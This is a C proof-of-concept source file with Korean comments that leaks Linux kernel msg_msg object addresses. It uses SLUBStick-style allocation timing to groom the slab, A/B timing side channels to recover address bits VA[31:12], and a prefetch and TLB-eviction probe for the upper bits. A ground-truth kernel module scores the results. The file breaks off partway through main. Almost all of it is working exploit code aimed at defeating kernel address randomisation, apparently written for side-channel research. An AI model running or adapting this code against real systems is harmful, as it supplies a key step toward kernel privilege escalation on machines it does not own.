// leak_blind.c — msg_msg 커널주소 누출 PoC, **완전 BLIND 버전** (정직한 end-to-end 측정)
//
// [원본과의 차이 — 왜 이 버전이 필요한가]
//   원본 leak_msg_address.c는 MASSAGE 성공을 GT로 확인하고(fill_fresh_page의
//   `same==32 && msg0 && msg1` 검사) 실패 시 재시도(run_massage 루프)해서, GT-검증된
//   완벽한 페이지에서만 LEAK로 넘어갔음. 그 결과 보고된 정확도는
//     P(leak 성공 | GT로 검증된 완벽한 massage)
//   라는 조건부 값이라, 실제 공격자가 못 하는 GT-gating으로 massage 실패를 걸러내
//   부풀려짐. 이 버전은 그 gating/retry를 제거해서 진짜 end-to-end를 측정한다.
//
// [BLIND 원칙]
//   - MASSAGE: spike(msgsnd 타이밍 = SLUBStick, blind 신호)로 fresh page를 잡으면
//     32개를 채우고 **GT 확인 없이 무조건 LEAK로 진행**. GT-기반 재시도 없음.
//   - GT 사용처는 오직 (a) 최종 채점(leak한 페이지 == msg0 실제 페이지?), 그리고
//     (b) 진단 로그(massage가 실제로 clean했는지). **진행 여부 결정엔 GT 미사용.**
//   - 따라서 blind massage가 dirty였으면 그대로 LEAK가 진행되고 대개 실패로 채점됨
//     → 이게 원본이 숨기던 실패이고, 정직한 성공률에 반영된다.
//
// [단계]
//  1. MASSAGE(blind): 첫 spike → 32개 채움 → 무조건 진행. clean/dirty는 로그만.
//  2. LEAK(blind)   : 슬롯 A/B 스캔 2번 [(q0-C),(q1-C)]의 교집합 = msg 슬롯.
//                     그 슬롯의 512개 4KB sub-page를 A/B 스캔 → outlier = msg 페이지.
//  3. DERIVE(C3.2)  : slab page는 page 정렬 → 객체 = slab_base + OBJ_SIZE*n.
//  4. VERIFY(채점)  : GT로 leak 페이지가 msg0 페이지와 일치하는지 확인.
//
// Build: make   Run: sudo insmod ../leak_4KB_in_2MB_with_gt/gt/msg_gt.ko target_len=64
//                    ./leak_blind <core> <dpm_base_hex> [rounds]

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <sched.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/ipc.h>
#include <sys/msg.h>
#include <x86intrin.h>

#ifndef MSG_COPY
#define MSG_COPY            040000              // msgrcv 비파괴 읽기(받아도 메시지 안 지움)
#endif
#ifndef MAP_HUGE_SHIFT
#define MAP_HUGE_SHIFT      26
#endif
#ifndef MAP_HUGE_2MB
#define MAP_HUGE_2MB        (21 << MAP_HUGE_SHIFT)
#endif

#define NUM_2MB_SLOTS       2048                // 2MB 슬롯 수 = VA[31:21] (11비트)
#define NUM_SUBPAGES        512                 // 한 2MB 안 4KB 페이지 수 = VA[20:12] (9비트)
#define SLOT_SIZE           (2UL * 1024 * 1024) // 2 MiB
#define PAGE_SIZE_4KB       4096
#define PROBE_BASE_SLOT     0x100000000UL       // phase1 슬롯 probe들의 user 베이스
#define PROBE_BASE_SUBPAGE  0x800000000UL       // phase2 sub-page 영역의 user 베이스
#define DEFAULT_ROUNDS      1500                // 한 측정당 라운드 수 (코어3 sweet spot: 1000/3000보다 P1_NONE 낮음)
#define MSG_PAYLOAD_SIZE    64                  // sizeof(msg_msg)48+64=112 → msg_msg-128
#define OBJ_SIZE            128                 // msg_msg-128 슬랩
#define OBJS_PER_PAGE       32                  // msg_msg-128: objs_per_slab=32 (4KB, 1 page)
#define CALIB_SAMPLES       1024                // MASSAGE 타이밍 보정 샘플 수
#define MASSAGE_RETRIES     48                  // MASSAGE spike 추측배치 최대 재시도
#define MASSAGE_MAX_SCAN    3000000             // MASSAGE spike 탐색 최대 횟수
#define SPIKE_MULT          3                   // SPIKE_THRESH = median*SPIKE_MULT (verify_massage: buddy new_slab만, partial 승격 무시)
// 고정 band (머신 보정값): 로그상 SUCCESS dt 2725~4260, 4000+ = dirty 지배.
//   relative band(med×배수)는 med 부풀면(주파수↓) 위로 밀려 high-dt dirty accept → MASS_DIRTY.
//   고정 band은 4000+ 무조건 거부 → 주파수 dirty를 NOSPIKE(재시도가능)로 전환.
#define BAND_LO_ABS         2700                // 고정 band 하한
#define BAND_HI_ABS         4000                // 고정 band 상한
#define PRE_FILL_Q          2048                // massage 전 warm partial slab 소진 (큐당 1개)
#define MEAS_Q_BUDGET       8000                // spike 탐색 최대 fresh-큐 수 (queue-per-message)
#define WARMUP_ROUNDS       150                 // 측정 전 버리는 워밍업 라운드
#define POSITIVE_THRESHOLD  4.0                 // 슬롯 스캔에서 "positive(충돌)" 임계 (cycle)
#define MAX_CANDIDATES      12                  // 후보 슬롯 최대 개수
#define DUMMY_QUEUES        8192                // msq0/msq1 분리용 dummy 큐 수 (~2MB)
#define SPRAY_COUNT         16384               // control 분리용 spray msg 수 (~2.6MB)
#define PAGE_BASE_MASK      (~0xFFFUL)          // 4KB page base 마스크

struct msg_buf {
    long mtype;
    char mtext[4096];
};

static unsigned        g_rounds;
static struct msg_buf *recv_buf;
static uint64_t       *samples_a, *samples_b;   // A/B 차분용 latency 버퍼
static int             VB = 0;                   // VERBOSE 환경변수 → 상세 진단 로그

// 만든 큐 id 전부 추적 (끝에 RMID로 정리 → SysV 누수 방지)
static int *tracked_queues, num_tracked, tracked_cap;

// ── 타이밍 헬퍼 ────────────────────────────────────────────────────────────
static inline uint64_t rdtsc_start(void)
{
    unsigned a, d;
    __asm__ __volatile__("lfence\nrdtsc\nlfence" : "=a"(a), "=d"(d) :: "memory");
    return ((uint64_t)d << 32) | a;
}

static inline uint64_t rdtsc_end(void)
{
    unsigned a, d, c;
    __asm__ __volatile__("rdtscp\nlfence" : "=a"(a), "=d"(d), "=c"(c) :: "memory");
    return ((uint64_t)d << 32) | a;
}

static inline uint64_t time_load(volatile char *p)
{
    uint64_t start = rdtsc_start();
    (void)*p;
    return rdtsc_end() - start;
}

static int cmp_u64(const void *a, const void *b)
{
    uint64_t x = *(uint64_t *)a, y = *(uint64_t *)b;
    return (x > y) - (x < y);
}

// ── 큐 추적/정리 ──────────────────────────────────────────────────────────
static void track_queue(int q)
{
    if (num_tracked >= tracked_cap) {
        tracked_cap = tracked_cap ? tracked_cap * 2 : 512;
        tracked_queues = realloc(tracked_queues, tracked_cap * sizeof(int));
    }
    tracked_queues[num_tracked++] = q;
}

static void cleanup_queues(void)
{
    for (int i = 0; i < num_tracked; i++)
        msgctl(tracked_queues[i], IPC_RMID, NULL);
}

// msg_gt sysfs param(last_addr / last_pagesize 등)을 unsigned long로 읽기 (GT, 채점용)
static unsigned long read_gt_param(const char *name)
{
    char path[128];
    snprintf(path, sizeof(path), "/sys/module/msg_gt/parameters/%s", name);
    int fd = open(path, O_RDONLY);
    if (fd < 0)
        return 0;

    char buf[32] = {0};
    if (read(fd, buf, 31) <= 0) {
        close(fd);
        return 0;
    }
    close(fd);
    return strtoul(buf, NULL, 0);
}

// "가장 최근 할당된 msg_msg 커널주소"
static unsigned long read_gt_last_addr(void)
{
    return read_gt_param("last_addr");
}

// slub_tier 모듈의 last_tier (0=FAST freelist, 1=PARTIAL node-partial, 2=FRESH new-page).
//   msg_gt와 나란히 로드해야 함(둘 다 load_msg kretprobe, 공존 가능). 없으면 -1.
static int read_tier(void)
{
    int fd = open("/sys/module/slub_tier/parameters/last_tier", O_RDONLY);
    if (fd < 0)
        return -1;
    char buf[16] = {0};
    int r = read(fd, buf, 15);
    close(fd);
    return r > 0 ? (int)strtol(buf, NULL, 0) : -1;
}
static const char *tier_name(int t)
{
    return t == 2 ? "FRESH" : t == 1 ? "PARTIAL" : t == 0 ? "FAST" : "?";
}

// A/B 차분 측정: 같은 probe에 대해 trigger만 qA/qB로 번갈아 → latency 차(median).
//   양쪽 다 msgrcv여야 syscall churn이 상쇄됨(no-op baseline은 불가).
//   delta>0 = qA가 probe와 더 충돌(=qA가 probe의 슬롯/페이지를 건드림).
static double measure_diff(volatile char *probe, int qa, int qb)
{
    unsigned na = 0, nb = 0;
    for (unsigned r = 0; r < 2 * (g_rounds + WARMUP_ROUNDS); r++) {
        int use_a = r & 1;                                  // 짝/홀로 A/B 번갈아 (드리프트 상쇄)
        (void)*probe; _mm_mfence();                         // PRIME
        msgrcv(use_a ? qa : qb, recv_buf, MSG_PAYLOAD_SIZE, 0, MSG_COPY | IPC_NOWAIT); // TRIGGER
        _mm_mfence();
        uint64_t t = time_load(probe);                      // PROBE
        if (r < 2 * WARMUP_ROUNDS)
            continue;
        if (use_a) samples_a[na++] = t;
        else       samples_b[nb++] = t;
    }
    qsort(samples_a, na, 8, cmp_u64);
    qsort(samples_b, nb, 8, cmp_u64);
    return (double)samples_a[na / 2] - (double)samples_b[nb / 2];
}

// 공유 pool 큐에 msg_msg 1개 전송(=kmalloc-128 객체 1개 할당) + msgsnd 사이클 반환.
//   큐가 꽉 차면(msgmnb) 새 큐로 이어감. SLUBStick 타이밍에 쓰임(느림=새 페이지).
static int pool_queue = -1;
static uint64_t measure_msg_alloc_time(struct msg_buf *msg)
{
    if (pool_queue < 0) {
        pool_queue = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
        track_queue(pool_queue);
    }
    uint64_t start = rdtsc_start();
    int err = msgsnd(pool_queue, msg, MSG_PAYLOAD_SIZE, IPC_NOWAIT); // kmalloc-128 1슬롯 할당
    uint64_t elapsed = rdtsc_end() - start;
    if (!err)
        return elapsed;
    if (errno == EAGAIN) {                                  // 큐 full → 새 큐
        pool_queue = -1;
        return measure_msg_alloc_time(msg);
    }
    return 0;
}

static void pin_to_core(int core)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(core, &set);
    if (sched_setaffinity(0, sizeof(set), &set))
        perror("affinity");
}

// 새 큐 하나 만들어 msg 1개 전송(=fresh msg_msg-128 할당) + msgsnd 사이클 반환.
//   verify_massage 방식: 항상 fresh 큐 → free-재사용(LIFO)로 옛 페이지 재점유 회피.
//   느림(dt≥thresh)=buddy 새 페이지. 공유 pool 큐(measure_msg_alloc_time)의 큐-overflow
//   경계 노이즈가 없어 spike가 순수 slab 경계를 가리킨다.
static uint64_t alloc_fresh_and_time(struct msg_buf *msg)
{
    int q = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
    if (q < 0)
        return 0;
    track_queue(q);
    uint64_t start = rdtsc_start();
    msgsnd(q, msg, MSG_PAYLOAD_SIZE, 0);
    return rdtsc_end() - start;
}

// ── MASSAGE ────────────────────────────────────────────────────────────────

// msgsnd 시간 분포에서 fresh new_slab spike 임계값 도출.
//   fast 클러스터 ↔ spike 클러스터 사이 "최대 gap"을 임계값으로 (median 변동에 강건).
//   극단 tail(>p98)은 스캔 제외 — 거대 outlier가 임계값을 띄우지 않게.
static uint64_t calibrate_spike_threshold(struct msg_buf *msg)
{
    // verify_massage 방식: fresh 큐당 1개 할당 타이밍 분포에서 median*SPIKE_MULT.
    //   fresh 페이지(buddy new_slab)만 느림 → spike. node-partial 승격(~1500cyc)은
    //   median×3 아래라 걸러진다. median+40 최저 마진으로 안전.
    uint64_t *samples = malloc(CALIB_SAMPLES * sizeof(uint64_t));
    for (int i = 0; i < CALIB_SAMPLES; i++) {
        uint64_t t = alloc_fresh_and_time(msg);
        samples[i] = t ? t : 1;
    }
    qsort(samples, CALIB_SAMPLES, 8, cmp_u64);

    uint64_t median = samples[CALIB_SAMPLES / 2];
    uint64_t p90 = samples[CALIB_SAMPLES * 90 / 100];
    uint64_t p99 = samples[CALIB_SAMPLES * 99 / 100];
    free(samples);

    if (VB) fprintf(stderr, "massage: calib med=%lu p90=%lu p99=%lu → 고정 band=[%d..%d]\n",
            (unsigned long)median, (unsigned long)p90, (unsigned long)p99,
            BAND_LO_ABS, BAND_HI_ABS);
    return median;   // band는 호출부에서 med×[LO..HI]로 계산
}

// spike 직후 fresh 페이지를 우리 msg_msg 32개로 채움 — **BLIND: 무조건 진행.**
//   slot0=spike alloc, slot1=msg0(q0), slot2=msg1(q1), slot3..31=pool filler.
//   원본과 달리 "32개 다 같은 페이지" GT 검사로 gating하지 않는다. 32개를 다 채우고
//   msg0_addr(채점용)를 기록한 뒤 항상 1을 반환. 여기서 읽는 GT(addrs[])는 오직
//   진단(clean/dirty 로그)과 채점 기준(msg0_addr)용이고, 진행 결정엔 안 쓴다.
static int fill_fresh_page_blind(struct msg_buf *msg, int q0, int q1, unsigned long spike_addr,
                                 uint64_t spike_dt, int spike_tier,
                                 unsigned long *msg0_addr, unsigned long *msg0_pagesize)
{
    unsigned long addrs[OBJS_PER_PAGE];

    addrs[0] = spike_addr;                              // slot0 = spike alloc (pool)
    msgsnd(q0, msg, MSG_PAYLOAD_SIZE, 0);
    addrs[1] = read_gt_last_addr();                     // msg0 (GT: 채점 기준)
    unsigned long ps0 = read_gt_param("last_pagesize"); // msg0 매핑 크기
    msgsnd(q1, msg, MSG_PAYLOAD_SIZE, 0);
    addrs[2] = read_gt_last_addr();                     // msg1
    for (int n = 3; n < OBJS_PER_PAGE; n++) {           // filler 29개 (fresh 큐: LIFO 재사용 회피)
        int fq = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
        if (fq >= 0) {
            track_queue(fq);
            msgsnd(fq, msg, MSG_PAYLOAD_SIZE, 0);
        }
        addrs[n] = read_gt_last_addr();
    }

    // 채점 기준: msg0 주소를 무조건 기록하고 진행 (gating 아님)
    *msg0_addr = addrs[1];
    *msg0_pagesize = ps0;

    // 진단 ONLY: blind massage가 실제로 clean이었나? (진행 여부엔 영향 없음)
    unsigned long base = addrs[1] & PAGE_BASE_MASK;     // msg0의 페이지 기준
    int same = 0;
    for (int k = 0; k < OBJS_PER_PAGE; k++)
        if (addrs[k] && (addrs[k] & PAGE_BASE_MASK) == base)
            same++;
    int m1 = (addrs[2] & PAGE_BASE_MASK) == base;
    int clean = (same == OBJS_PER_PAGE && m1);
    if (VB)
        fprintf(stderr, "massage-blind: clean=%d spike_tier=%s(%d) dt=%lu base=0x%012lx same=%d/%d m1=%d pagesize=%luKB (진행)\n",
                clean, tier_name(spike_tier), spike_tier, (unsigned long)spike_dt,
                base >> 12, same, OBJS_PER_PAGE, m1, ps0 >> 10);
    else
        fprintf(stderr, "massage-blind: clean=%d pagesize=%luKB\n", clean, ps0 >> 10);
    return 1;                                           // 항상 진행
}

// dt가 clean 페이지 band-pass 안인지 (clean은 낮은 dt: med×[3.4..4.7], dirty는 med×5+).
static int in_clean_band(uint64_t dt, uint64_t band_lo, uint64_t band_hi)
{
    return dt >= band_lo && dt <= band_hi;
}

// BLIND massage (band-pass): dt가 clean 띠[med×3..med×4.5]에 든 첫 spike를 잡아 채운다.
//   clean은 dirty보다 dt 낮음(fresh 페이지 PCP 할당). GT-gating/재시도 없음.
static int run_massage_blind(struct msg_buf *msg, int q0, int q1, uint64_t median,
                             unsigned long *msg0_addr, unsigned long *msg0_pagesize)
{
    uint64_t band_lo = BAND_LO_ABS;   // 고정 band (med 무관)
    uint64_t band_hi = BAND_HI_ABS;
    (void)median;                     // median은 진단 출력용만

    // PRE_FILL: warm partial slab 소진 → 이후 spike가 진짜 fresh 32-slot slab.
    for (int i = 0; i < PRE_FILL_Q; i++) {
        int q = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
        if (q < 0)
            break;
        track_queue(q);
        msgsnd(q, msg, MSG_PAYLOAD_SIZE, 0);
    }

    long idx = 0;
    while (idx < MEAS_Q_BUDGET) {
        uint64_t dt = alloc_fresh_and_time(msg);            // fresh 큐당 1개 (LIFO 회피)
        idx++;

        if (!in_clean_band(dt, band_lo, band_hi))           // band-pass: clean 띠만 accept
            continue;

        unsigned long spike_addr = read_gt_last_addr();     // GT: 진단 base용 (slot0)
        int spike_tier = read_tier();                       // TIER-EXP: spike의 SLUB tier (fills 전에 캡처)

        fill_fresh_page_blind(msg, q0, q1, spike_addr, dt, spike_tier, msg0_addr, msg0_pagesize);
        return 1;                                           // 첫 spike에서 즉시 진행
    }
    fprintf(stderr, "massage-blind: FAIL — spike 자체를 못 찾음 (idx=%ld)\n", idx);
    return 0;
}

// ── LEAK ────────────────────────────────────────────────────────────────────

// control victim 큐: spray로 frontier를 밀어 msgC를 다른 슬롯에 두고 큐 id 반환.
//   msgC는 A/B 차분의 기준 B. msg0과 다른 슬롯이어야 차분에서 msg 신호가 안 지워짐.
//   *control_addr 에 msgC의 커널주소(진단용 — msg0과 같은 슬롯이면 차분 상쇄)를 채움.
static int setup_control_queue(struct msg_buf *msg, unsigned long *control_addr)
{
    for (long i = 0; i < SPRAY_COUNT; i++)
        measure_msg_alloc_time(msg);
    int q = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
    track_queue(q);
    msgsnd(q, msg, MSG_PAYLOAD_SIZE, 0);
    *control_addr = read_gt_last_addr();
    return q;
}

// 슬롯 하나(VA[31:21]==slot)를 probe로 매핑 + fault-in. 실패 시 NULL.
//   use_2mb=0: 4KB probe (common 2MB-target에 신호 강함 +10, fast path).
//   use_2mb=1: 2MB hugepage probe (2MB/4KB target 둘 다 신호, fallback). bit_sweep상
//              4KB probe는 4KB-target에 장님(4KB-4KB=0)이라 그때만 2MB로 재스캔.
//   hugepage 부족 가능 → 슬롯당 map→측정→unmap 재사용.
static volatile char *map_slot_probe(unsigned slot, int use_2mb)
{
    uintptr_t addr = PROBE_BASE_SLOT | ((uintptr_t)slot << 21);
    int flags = MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE;
    if (use_2mb)
        flags |= MAP_HUGETLB | MAP_HUGE_2MB;
    void *m = mmap((void *)addr, use_2mb ? SLOT_SIZE : PAGE_SIZE_4KB,
                   PROT_READ | PROT_WRITE, flags, -1, 0);
    if (m == MAP_FAILED)
        return NULL;
    *(volatile char *)addr = 1;                             // fault-in
    return (volatile char *)addr;
}

// phase1: 모든 슬롯을 주어진 probe 크기로 스캔, d0/d1 채움. 반환 = skip된 슬롯 수.
static int phase1_scan(int q0, int q1, int qC, int use_2mb, double *d0, double *d1)
{
    size_t len = use_2mb ? SLOT_SIZE : PAGE_SIZE_4KB;
    int n_skip = 0;
    for (unsigned v = 0; v < NUM_2MB_SLOTS; v++) {
        volatile char *probe = map_slot_probe(v, use_2mb);
        if (!probe) {                                       // 매핑 실패 → skip
            d0[v] = d1[v] = 0.0;
            n_skip++;
            continue;
        }
        d0[v] = measure_diff(probe, q0, qC);                // (msg0 - msgC)
        d1[v] = measure_diff(probe, q1, qC);                // (msg1 - msgC)
        munmap((void *)probe, len);
    }
    return n_skip;
}

// 후보 점수 = min(d0,d1) (두 스캔 다 충돌해야 msg 슬롯). delta 큰 순으로 정렬용.
struct cand_score { int slot; double score; };
static int cmp_cand_desc(const void *a, const void *b)
{
    double x = ((const struct cand_score *)a)->score;
    double y = ((const struct cand_score *)b)->score;
    return (x < y) - (x > y);                               // 내림차순
}

// 두 스캔 다 threshold 넘는 슬롯 중 점수 상위 MAX_CANDIDATES개를 후보로.
//   (예전엔 v=0부터 첫 K개 → 낮은 슬롯 노이즈가 진짜 GT를 밀어내는 버그. 이제 top-K.)
//   msq0(d0만)/msq1(d1만)은 min()으로 탈락, 공통 노이즈는 qC 차분으로 이미 0.
static int find_candidates(const double *d0, const double *d1, int *candidate_slots)
{
    struct cand_score *all = malloc(NUM_2MB_SLOTS * sizeof(*all));
    int m = 0;
    for (unsigned v = 0; v < NUM_2MB_SLOTS; v++) {
        if (d0[v] >= POSITIVE_THRESHOLD && d1[v] >= POSITIVE_THRESHOLD) {
            all[m].slot = (int)v;
            all[m].score = d0[v] < d1[v] ? d0[v] : d1[v];   // 약한 쪽
            m++;
        }
    }
    qsort(all, m, sizeof(*all), cmp_cand_desc);
    int n = m < MAX_CANDIDATES ? m : MAX_CANDIDATES;
    for (int i = 0; i < n; i++)
        candidate_slots[i] = all[i].slot;
    free(all);
    return n;
}

// 후보 슬롯의 512개 4KB sub-page를 A/B 스캔 → min outlier = msg 페이지(VA[20:12]).
//   msg가 실제 있는 4KB 페이지만 VA[20:12]까지 일치 → predictor warming으로 latency 최소.
//   매핑 실패 시 -1.
static int cmp_double(const void *a, const void *b)
{
    double x = *(const double *)a, y = *(const double *)b;
    return (x > y) - (x < y);
}

// 후보 슬롯의 512개 4KB sub-page를 A/B 스캔 → msg 페이지(VA[20:12]) 반환.
//   match는 bulk(중앙값)에서 가장 멀리 떨어진 outlier:
//     2MB target → 전부 충돌(~10), match만 낮음 → 아래 outlier(argmin)
//     4KB/1GB target → 대부분 무충돌(~0), match만 솟음 → 위 outlier(argmax)
//   |delta − median| 최대로 고르면 두 polarity를 자동 처리. 매핑 실패 시 -1.
static int locate_subpage(unsigned slot, int q0, int qC, double *prof)
{
    uintptr_t region = PROBE_BASE_SUBPAGE | ((uintptr_t)slot << 21);
    void *m = mmap((void *)region, SLOT_SIZE, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE, -1, 0);
    if (m == MAP_FAILED) {
        perror("mmap2");
        return -1;
    }
    for (unsigned s = 0; s < NUM_SUBPAGES; s++)
        *((volatile char *)region + (size_t)s * PAGE_SIZE_4KB) = 1; // 512 페이지 fault-in

    // R회 sweep 누적 → sub-cycle dip이 정수-median 노이즈 위로 드러남.
    //   outer=반복 / inner=subpage 로 짜야 per-sweep 드리프트가 상쇄됨.
    #define P2_REPS 4
    double d[NUM_SUBPAGES] = {0}, sorted[NUM_SUBPAGES];
    for (int r = 0; r < P2_REPS; r++)
        for (unsigned s = 0; s < NUM_SUBPAGES; s++)
            d[s] += measure_diff((volatile char *)region + (size_t)s * PAGE_SIZE_4KB, q0, qC);
    if (prof)
        for (unsigned s = 0; s < NUM_SUBPAGES; s++) prof[s] = d[s];  // 진단(합계)
    munmap((void *)region, SLOT_SIZE);

    memcpy(sorted, d, sizeof(sorted));
    qsort(sorted, NUM_SUBPAGES, sizeof(double), cmp_double);
    double median = sorted[NUM_SUBPAGES / 2];

    int best = 0;
    double best_dev = -1.0;
    for (unsigned s = 0; s < NUM_SUBPAGES; s++) {
        double dev = d[s] - median;
        if (dev < 0)
            dev = -dev;
        if (dev > best_dev) {
            best_dev = dev;
            best = (int)s;
        }
    }
    return best;
}

// ── DERIVE(C3.2) + VERIFY ───────────────────────────────────────────────────
static void report_results(int num_candidates, const int *candidate_slots, const int *candidate_subpages,
                           const double *d0, const double *d1, unsigned long dpm_base,
                           unsigned long msg0_addr, unsigned long control_addr, unsigned long msg0_pagesize)
{
    unsigned gt_slot = (unsigned)((msg0_addr >> 21) & 0x7FF);
    unsigned gt_subpage = (unsigned)((msg0_addr >> 12) & 0x1FF);
    unsigned ctl_slot = (unsigned)((control_addr >> 21) & 0x7FF);  // msgC 슬롯
    int ctl_aliases = (ctl_slot == gt_slot);                       // qC가 msg와 같은 슬롯? → 차분 상쇄

    // 진단: 실패 모드 구분 — (a)후보 0개 / (b)GT 슬롯 누락·오선택 / (c)sub 오선택
    int gt_idx = -1;
    for (int c = 0; c < num_candidates; c++)
        if (candidate_slots[c] == (int)gt_slot)
            gt_idx = c;
    fprintf(stderr, "leak-dbg: ncand=%d gt=(0x%03x,0x%03x) pgsz=%luKB d0[gt]=%.1f d1[gt]=%.1f ctl_slot=0x%03x%s cands=[",
            num_candidates, gt_slot, gt_subpage, msg0_pagesize >> 10, d0[gt_slot], d1[gt_slot],
            ctl_slot, ctl_aliases ? "(ALIAS!)" : "");
    for (int c = 0; c < num_candidates; c++)
        fprintf(stderr, "%s0x%03x", c ? "," : "", candidate_slots[c]);
    if (gt_idx >= 0)
        fprintf(stderr, "] gt_in_cand sub=0x%03x%s\n",
                candidate_subpages[gt_idx], candidate_subpages[gt_idx] == (int)gt_subpage ? "=OK" : "!=gt(c)");
    else
        fprintf(stderr, "] gt_NOT_in_cand(b)\n");

    if (!VB) return;   // 아래는 사람용 진단(page leak 등) — 벤치는 안 씀
    int hit = -1;
    for (int c = 0; c < num_candidates; c++) {
        unsigned page_number = (candidate_slots[c] << 9) | candidate_subpages[c]; // leak한 VA[31:12]
        uintptr_t slab_base = (dpm_base & ~0xFFFFFFFFUL) |  // VA[31:12]는 정확, 상위는 가정
                              ((uintptr_t)candidate_slots[c] << 21) |
                              ((uintptr_t)candidate_subpages[c] << 12);
        int match = (candidate_slots[c] == (int)gt_slot && candidate_subpages[c] == (int)gt_subpage);
        printf("  page%d: VA[31:12]=0x%05x slab_base=0x%012lx (objs = base+%d*n, n<%d)%s\n",
               c, page_number, slab_base, OBJ_SIZE, OBJS_PER_PAGE, match ? "  <== msg page" : "");
        if (match) hit = c;
    }

    printf("GT msg0 = 0x%016lx  page VA[31:12]=0x%05lx  off 0x%03lx\n",
           msg0_addr, (msg0_addr >> 12) & 0xFFFFF, msg0_addr & 0xFFF);
    if (hit < 0) {
        printf("=> FAIL: msg page not leaked\n");
        return;
    }
    unsigned long off = msg0_addr & 0xFFF;                  // msg0의 페이지 내 byte offset
    int on_page = (off % OBJ_SIZE == 0) && off < 4096;      // OBJ_SIZE 배수면 슬랩 정렬
    printf("=> page leak %s ; msg0 at offset 0x%03lx = obj %lu  -> msg0 IS slab_base+%d*%lu %s\n",
           num_candidates == 1 ? "UNIQUE" : "(multi-candidate)", off, off / OBJ_SIZE, OBJ_SIZE, off / OBJ_SIZE,
           on_page ? "✓" : "(off not slab-aligned?!)");
}

// ── BAND LEAK (상위비트 VA[35:32]) ─────────────────────────────────────────
//   way-pred가 준 VA[31:12](lo)에 대해, 16개 band 후보를 THP 2MB eviction-set +
//   msgrcv(타겟큐) 트리거 + prefetcht0 hit/miss로 판별. 정답 band만 median 낮음.
#include <sys/mman.h>
#define DMAP_BASE   0xffff888000000000UL
#define BAND_GB4    0x100000000UL
#define BAND_NEV    24
#define BAND_STEP   (1UL << 28)          // 256MB: VA[27:21] 유지하며 페이지 구분
#ifndef MADV_HUGEPAGE
#define MADV_HUGEPAGE 14
#endif

static int leak_band(int qtrig, unsigned long lo)   // lo = VA[31:12] (page-aligned low32)
{
    static char *ev[BAND_NEV];
    unsigned set = (unsigned)((lo >> 21) & 0x7f);    // 객체 2MB TLB set (L1·L2 공통)
    unsigned long eb = 0x10000000000UL | ((unsigned long)set << 21);
    for (int i = 0; i < BAND_NEV; i++) {             // THP anonymous 2MB evict-set (unprivileged)
        void *p = mmap((void *)(eb + (unsigned long)i * BAND_STEP), 1 << 21,
                       PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE, -1, 0);
        if (p == MAP_FAILED) { fprintf(stderr, "band: THP mmap fail @%d\n", i); return -1; }
        madvise(p, 1 << 21, MADV_HUGEPAGE);
        memset(p, 1, 1 << 21);                       // 터치 → 2MB THP 페이지 확보
        ev[i] = p;
    }
    int N = 2000;
    uint64_t *buf = malloc((size_t)N * 8);
    struct msg_buf rb;
    int best = -1; uint64_t bm = ~0UL;
    for (int b = 0; b < 16; b++) {
        uintptr_t c = DMAP_BASE + (uint64_t)b * BAND_GB4 + lo;
        for (int i = 0; i < N; i++) {
            for (int j = 0; j < BAND_NEV; j++) (void)*(volatile char *)ev[j];   // EVICT 2MB set
            _mm_mfence();
            msgrcv(qtrig, &rb, MSG_PAYLOAD_SIZE, 0, MSG_COPY | IPC_NOWAIT);      // TRIGGER (obj access)
            uint64_t s, e;
            _mm_mfence(); _mm_lfence(); s = __rdtsc(); _mm_lfence();
            asm volatile("prefetcht0 (%0)" :: "r"(c) : "memory");               // MEASURE
            _mm_lfence(); e = __rdtsc();
            buf[i] = e - s;
        }
        qsort(buf, N, 8, cmp_u64);
        uint64_t md = buf[N / 2];
        if (md < bm) { bm = md; best = b; }
    }
    for (int i = 0; i < BAND_NEV; i++) munmap(ev[i], 1 << 21);
    free(buf);
    return best;
}

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "Usage: %s <core> <dpm_base_hex> [rounds]\n", argv[0]);
        return 1;
    }

    VB = (getenv("VERBOSE") != NULL);      // VERBOSE=1 ./leak_fulladdr ... → 상세 로그
    int core = atoi(argv[1]);
    pin_to_core(core);

    unsigned long dpm_base = strtoul(argv[2], NULL, 0);     // VA[47:32] 라벨용(가정값; leak엔 미사용)
    g_rounds = (argc >= 4) ? (unsigned)strtoul(argv[3], NULL, 0) : DEFAULT_ROUNDS;

    struct msg_buf msg;
    msg.mtype = 1;
    memset(msg.mtext, 0x41, MSG_PAYLOAD_SIZE);

    // 큐 생성: q0, [dummy], q1.
    //   dummy를 q0/q1 사이에 끼워 msq0/msq1(msg_queue 캐시)을 다른 슬롯으로 분리.
    int q0 = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
    track_queue(q0);
    for (int i = 0; i < DUMMY_QUEUES; i++) {
        int q = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
        if (q < 0)
            break;
        track_queue(q);
    }
    int q1 = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
    track_queue(q1);

    uint64_t median = calibrate_spike_threshold(&msg);

    unsigned long msg0_addr = 0, msg0_pagesize = 0;
    if (!run_massage_blind(&msg, q0, q1, median, &msg0_addr, &msg0_pagesize)) {
        cleanup_queues();
        return 1;
    }

    unsigned long control_addr = 0;
    int qC = setup_control_queue(&msg, &control_addr);

    recv_buf = malloc(sizeof(*recv_buf));
    samples_a = malloc(g_rounds * 8);
    samples_b = malloc(g_rounds * 8);

    // ── LEAK phase1: dual-probe ──
    //   (1) 4KB probe 먼저 — common 2MB-target에 신호 강함(+10), SNR 좋음.
    //   (2) 후보 0개면 2MB probe로 fallback — 4KB/1GB target은 4KB probe에 장님
    //       (bit_sweep 4KB-4KB=0)이라 2MB로만 잡힘.
    double *d0 = malloc(NUM_2MB_SLOTS * sizeof(*d0));
    double *d1 = malloc(NUM_2MB_SLOTS * sizeof(*d1));
